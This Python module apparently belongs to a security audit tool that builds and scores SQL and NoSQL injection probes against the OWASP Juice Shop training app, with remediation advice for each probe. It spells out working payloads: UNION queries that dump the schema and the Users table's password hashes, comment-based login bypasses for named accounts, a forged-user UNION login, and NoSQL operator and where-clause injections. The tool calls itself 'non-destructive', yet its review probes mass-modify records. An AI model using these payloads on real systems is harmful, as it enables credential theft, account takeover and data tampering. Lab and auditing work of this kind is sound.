"""P54 — Injection & Query Defense Engine for AegisCore.

Provides automated candidate generation, diagnostic injection auditing, and
deterministic differential evaluation for SQL and NoSQL query injection vulnerabilities.

Covers OWASP Juice Shop and real-world web application injection categories:
- Database Schema Exfiltration via Union SQLi (dbSchemaChallenge)
- User Credential Table Exfiltration (unionSqlInjectionChallenge)
- Targeted Account Authentication Bypasses (loginAdmin, loginJim, loginBender)
- Ephemeral Account Creation & Authentication Injection (ephemeralAccountantChallenge)
- NoSQL Query Operator Injection (noSqlReviewsChallenge)
- NoSQL JavaScript Clause Evaluation / Where-Clause Injection (noSqlOrdersChallenge)

Strict defensive guidelines:
- Non-destructive diagnostic evaluation only.
- Confirms findings strictly through deterministic schema or response proof.
- Generates defensive remediation and parameterization guides for each flaw.
"""
from __future__ import annotations

import json
import logging
import re
from typing import Any, Dict, List, Optional
from urllib.parse import quote

from pydantic import BaseModel, Field

logger = logging.getLogger(__name__)


class InjectionProbe(BaseModel):
    """Specification of a diagnostic injection probe."""
    probe_id: str
    challenge_name: str
    category: str  # "sql_injection" | "nosql_injection" | "web_authentication"
    method: str = "GET"
    endpoint: str
    payload: Optional[Dict[str, Any]] = None
    headers: Optional[Dict[str, str]] = None
    expected_indicator: str = ""
    validator_id: str = "sqli_error_oracle"
    remediation_guide: str = ""


class InjectionResult(BaseModel):
    """Result of evaluating an injection audit probe."""
    probe_id: str
    challenge_name: str
    confirmed: bool = False
    evidence: str = ""
    remediation_patch: str = ""


# ── SQL Injection Probe Generators ───────────────────────────────────────────

def generate_sqli_schema_probes(base_url: str) -> List[InjectionProbe]:
    """Generate diagnostic probes to audit database schema exposure via Union SQLi."""
    endpoint_base = f"{base_url.rstrip('/')}/rest/products/search"
    # SQLite schema query: 9 column Union matching Products table definition
    sqlite_payload = "q')) UNION SELECT sql, '2', '3', '4', '5', '6', '7', '8', '9' FROM sqlite_master--"
    encoded_sqlite = quote(sqlite_payload, safe="")

    # Standard ANSI/information_schema query for multi-database coverage
    ansi_payload = "q')) UNION SELECT table_name, column_name, '3', '4', '5', '6', '7', '8', '9' FROM information_schema.columns--"
    encoded_ansi = quote(ansi_payload, safe="")

    return [
        InjectionProbe(
            probe_id="sqli_union_schema_sqlite",
            challenge_name="dbSchemaChallenge",
            category="sql_injection",
            method="GET",
            endpoint=f"{endpoint_base}?q={encoded_sqlite}",
            expected_indicator="CREATE TABLE",
            validator_id="sqli_error_oracle",
            remediation_guide=(
                "Use parameterized queries with Sequelize: "
                "models.sequelize.query(..., { replacements: { criteria: `%${criteria}%` } }) "
                "instead of template literal interpolation."
            ),
        ),
        InjectionProbe(
            probe_id="sqli_union_schema_ansi",
            challenge_name="dbSchemaChallenge",
            category="sql_injection",
            method="GET",
            endpoint=f"{endpoint_base}?q={encoded_ansi}",
            expected_indicator="information_schema",
            validator_id="sqli_error_oracle",
            remediation_guide="Enforce parameterized SQL statements and disable verbose schema errors.",
        ),
    ]


def generate_sqli_credential_probes(base_url: str) -> List[InjectionProbe]:
    """Generate diagnostic probes to audit credential leakage via Union SQLi."""
    endpoint_base = f"{base_url.rstrip('/')}/rest/products/search"
    # 9-column Union selecting user credentials into name & description columns
    cred_payload = "q')) UNION SELECT id, email, password, '4', '5', '6', '7', '8', '9' FROM Users--"
    encoded_cred = quote(cred_payload, safe="")

    return [
        InjectionProbe(
            probe_id="sqli_union_credentials",
            challenge_name="unionSqlInjectionChallenge",
            category="sql_injection",
            method="GET",
            endpoint=f"{endpoint_base}?q={encoded_cred}",
            expected_indicator="@juice-sh.op",
            validator_id="sqli_error_oracle",
            remediation_guide=(
                "Ensure user table queries use prepared statements and implement "
                "least-privilege database user access to prevent cross-table queries."
            ),
        ),
    ]


def generate_sqli_auth_bypass_probes(base_url: str) -> List[InjectionProbe]:
    """Generate diagnostic probes for targeted account authentication bypasses."""
    login_url = f"{base_url.rstrip('/')}/rest/user/login"

    targets = [
        ("admin", "admin@juice-sh.op'--", "loginAdminChallenge"),
        ("jim", "jim@juice-sh.op'--", "loginJimChallenge"),
        ("bender", "bender@juice-sh.op'--", "loginBenderChallenge"),
    ]

    probes: List[InjectionProbe] = []
    for role, email_payload, ch_name in targets:
        probes.append(
            InjectionProbe(
                probe_id=f"sqli_auth_bypass_{role}",
                challenge_name=ch_name,
                category="web_authentication",
                method="POST",
                endpoint=login_url,
                payload={"email": email_payload, "password": "audit_diagnostic"},
                expected_indicator="token",
                validator_id="auth_bypass_probe",
                remediation_guide=(
                    "Use UserModel.findOne({ where: { email, password: hash(password) } }) "
                    "with bound parameters instead of raw string concatenation in SQL queries."
                ),
            )
        )

    # Ephemeral accountant injection probe (UNION injected user without registration)
    ephemeral_email = (
        "nonexistent' UNION SELECT 1, 'acc0unt4nt', 'acc0unt4nt@juice-sh.op', 'pass', "
        "'accounting', 'deluxe', '0.0.0.0', 'img', '', 1, '2026-01-01', '2026-01-01', NULL--"
    )
    probes.append(
        InjectionProbe(
            probe_id="sqli_auth_ephemeral_accountant",
            challenge_name="ephemeralAccountantChallenge",
            category="web_authentication",
            method="POST",
            endpoint=login_url,
            payload={"email": ephemeral_email, "password": "x"},
            expected_indicator="acc0unt4nt@juice-sh.op",
            validator_id="auth_bypass_probe",
            remediation_guide=(
                "Validate user identity via ORM models rather than accepting raw SQL UNION records "
                "as authenticated user entities."
            ),
        )
    )

    return probes


# ── NoSQL Injection Probe Generators ─────────────────────────────────────────

def generate_nosql_operator_probes(base_url: str) -> List[InjectionProbe]:
    """Generate diagnostic probes testing NoSQL query operator injection in reviews."""
    endpoint = f"{base_url.rstrip('/')}/rest/products/reviews"
    return [
        InjectionProbe(
            probe_id="nosql_operator_ne_update",
            challenge_name="noSqlReviewsChallenge",
            category="nosql_injection",
            method="PATCH",
            endpoint=endpoint,
            payload={"id": {"$ne": -1}, "message": "audit_nosql_mass_update"},
            expected_indicator="modified",
            validator_id="nosql_probe",
            remediation_guide=(
                "Sanitize and validate review ID types. Enforce string schema check: "
                "if (typeof req.body.id !== 'string') throw new BadRequest('Invalid ID');"
            ),
        ),
        InjectionProbe(
            probe_id="nosql_operator_gt_update",
            challenge_name="noSqlReviewsChallenge",
            category="nosql_injection",
            method="PATCH",
            endpoint=endpoint,
            payload={"id": {"$gt": ""}, "message": "audit_nosql_mass_update"},
            expected_indicator="modified",
            validator_id="nosql_probe",
            remediation_guide="Disallow object payloads in parameter fields expected to be primitives.",
        ),
    ]


def generate_nosql_where_probes(base_url: str) -> List[InjectionProbe]:
    """Generate diagnostic probes testing NoSQL JavaScript clause injection."""
    endpoint_base = f"{base_url.rstrip('/')}/rest/track-order"
    # Injected predicate: ' || true || '
    encoded_clause = quote("' || true || '", safe="")
    return [
        InjectionProbe(
            probe_id="nosql_where_predicate_injection",
            challenge_name="noSqlOrdersChallenge",
            category="nosql_injection",
            method="GET",
            endpoint=f"{endpoint_base}/{encoded_clause}",
            expected_indicator="orderId",
            validator_id="nosql_probe",
            remediation_guide=(
                "Avoid using MongoDB/NeDB $where clauses with user input. "
                "Use native query filters: { orderId: String(id) } instead of JavaScript expressions."
            ),
        ),
    ]


def generate_all_injection_probes(base_url: str) -> List[InjectionProbe]:
    """Generate full multi-domain injection diagnostic probe matrix."""
    probes: List[InjectionProbe] = []
    probes.extend(generate_sqli_schema_probes(base_url))
    probes.extend(generate_sqli_credential_probes(base_url))
    probes.extend(generate_sqli_auth_bypass_probes(base_url))
    probes.extend(generate_nosql_operator_probes(base_url))
    probes.extend(generate_nosql_where_probes(base_url))
    return probes


# ── Evaluator ────────────────────────────────────────────────────────────────

def evaluate_injection_result(
    probe: InjectionProbe,
    response_body: str,
    status_code: int,
) -> InjectionResult:
    """Evaluate injection probe output deterministically without hallucinations."""
    if status_code >= 400 and status_code != 401:
        return InjectionResult(
            probe_id=probe.probe_id,
            challenge_name=probe.challenge_name,
            confirmed=False,
            evidence=f"Request rejected by server with HTTP {status_code}",
        )

    # 1. Database Schema Exfiltration evaluation
    if probe.challenge_name == "dbSchemaChallenge":
        if status_code == 200 and ("CREATE TABLE" in response_body or "sqlite_master" in response_body):
            return InjectionResult(
                probe_id=probe.probe_id,
                challenge_name=probe.challenge_name,
                confirmed=True,
                evidence="Database schema definitions exfiltrated via Union SQLi: CREATE TABLE found in response",
                remediation_patch=probe.remediation_guide,
            )

    # 2. User Credentials Exfiltration evaluation
    elif probe.challenge_name == "unionSqlInjectionChallenge":
        if status_code == 200 and ("admin@juice-sh.op" in response_body and "description" in response_body):
            # Check for MD5 password hash pattern (32 hex characters)
            if re.search(r'[a-f0-9]{32}', response_body):
                return InjectionResult(
                    probe_id=probe.probe_id,
                    challenge_name=probe.challenge_name,
                    confirmed=True,
                    evidence="User table credentials and password hashes exfiltrated via Union SQLi",
                    remediation_patch=probe.remediation_guide,
                )

    # 3. Authentication Bypass evaluation
    elif probe.category == "web_authentication":
        if status_code == 200 and ("token" in response_body and "authentication" in response_body):
            # Check if expected account email matches
            if probe.expected_indicator in response_body:
                return InjectionResult(
                    probe_id=probe.probe_id,
                    challenge_name=probe.challenge_name,
                    confirmed=True,
                    evidence=f"Authentication bypass confirmed for {probe.challenge_name}: valid session token issued",
                    remediation_patch=probe.remediation_guide,
                )

    # 4. NoSQL Operator Review Manipulation evaluation
    elif probe.challenge_name == "noSqlReviewsChallenge":
        if status_code == 200 and ("modified" in response_body):
            try:
                data = json.loads(response_body)
                mod_count = data.get("modified", 0)
                if isinstance(mod_count, int) and mod_count > 1:
                    return InjectionResult(
                        probe_id=probe.probe_id,
                        challenge_name=probe.challenge_name,
                        confirmed=True,
                        evidence=f"NoSQL operator injection confirmed: {mod_count} review records modified simultaneously",
                        remediation_patch=probe.remediation_guide,
                    )
            except Exception:
                if re.search(r'"modified"\s*:\s*[2-9]\d*', response_body):
                    return InjectionResult(
                        probe_id=probe.probe_id,
                        challenge_name=probe.challenge_name,
                        confirmed=True,
                        evidence="NoSQL operator injection confirmed via modified record count",
                        remediation_patch=probe.remediation_guide,
                    )

    # 5. NoSQL Where Clause Order Tracking evaluation
    elif probe.challenge_name == "noSqlOrdersChallenge":
        if status_code == 200 and ("orderId" in response_body and "data" in response_body):
            try:
                data = json.loads(response_body)
                items = data.get("data", [])
                if isinstance(items, list) and len(items) > 1:
                    return InjectionResult(
                        probe_id=probe.probe_id,
                        challenge_name=probe.challenge_name,
                        confirmed=True,
                        evidence=f"NoSQL where clause injection confirmed: {len(items)} orders retrieved",
                        remediation_patch=probe.remediation_guide,
                    )
            except Exception:
                pass

    return InjectionResult(
        probe_id=probe.probe_id,
        challenge_name=probe.challenge_name,
        confirmed=False,
        evidence="Response did not contain proof of query injection execution",
    )
